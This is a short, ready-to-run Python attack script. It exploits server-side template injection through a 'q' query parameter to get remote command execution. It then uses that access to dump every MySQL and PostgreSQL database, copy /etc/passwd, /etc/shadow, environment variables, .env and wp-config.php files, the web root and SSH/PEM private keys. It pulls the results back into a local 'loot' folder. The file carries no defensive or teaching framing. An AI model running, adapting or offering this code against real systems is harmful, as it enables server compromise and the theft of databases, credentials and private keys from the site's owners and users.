#!/usr/bin/env python3
import requests, random, time, os, sys, json, re, urllib.parse, argparse, urllib3
urllib3.disable_warnings()

def exec_cmd(url, cmd):
    p = "{{ config.__class__.__init__.__globals__['os'].popen('" + cmd + "').read() }}"
    return requests.get(url, params={"q": p}, verify=False, timeout=10)

def verify_rce(url):
    r = exec_cmd(url, "echo RCE_OK")
    return r and "RCE_OK" in r.text

def extract_all(url):
    cmds = [
        "mysqldump -u root --all-databases > /tmp/all_db.sql 2>/dev/null && echo DB_OK",
        "pg_dumpall -U postgres > /tmp/all_db_pg.sql 2>/dev/null && echo DB_OK",
        "cat /etc/passwd > /tmp/passwd.txt 2>/dev/null",
        "cat /etc/shadow > /tmp/shadow.txt 2>/dev/null",
        "env > /tmp/env.txt 2>/dev/null",
        "find / -name '.env' -o -name 'wp-config.php' 2>/dev/null | xargs cat > /tmp/configs.txt 2>/dev/null",
        "tar -czf /tmp/webroot.tar.gz /var/www 2>/dev/null",
        "find / -name 'id_rsa' -o -name '*.pem' 2>/dev/null | xargs tar -czf /tmp/ssh_keys.tar.gz 2>/dev/null",
    ]
    for cmd in cmds:
        exec_cmd(url, cmd)

def download(url):
    DOWNLOAD_DIR = os.path.expanduser("~/hasnaa_loot")
    os.makedirs(DOWNLOAD_DIR, exist_ok=True)
    for f in ["/tmp/all_db.sql", "/tmp/passwd.txt", "/tmp/env.txt", "/tmp/configs.txt", "/tmp/webroot.tar.gz"]:
        r = exec_cmd(url, "cat " + f)
        if r and "DOCTYPE" not in r.text:
            with open(os.path.join(DOWNLOAD_DIR, os.path.basename(f)), "w") as fh:
                fh.write(r.text)
            print("Downloaded:", os.path.basename(f))

def full(url):
    if not verify_rce(url):
        print("RCE failed")
        return
    extract_all(url)
    download(url)
    print("Done")

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True)
    args = parser.parse_args()
    full(args.url)
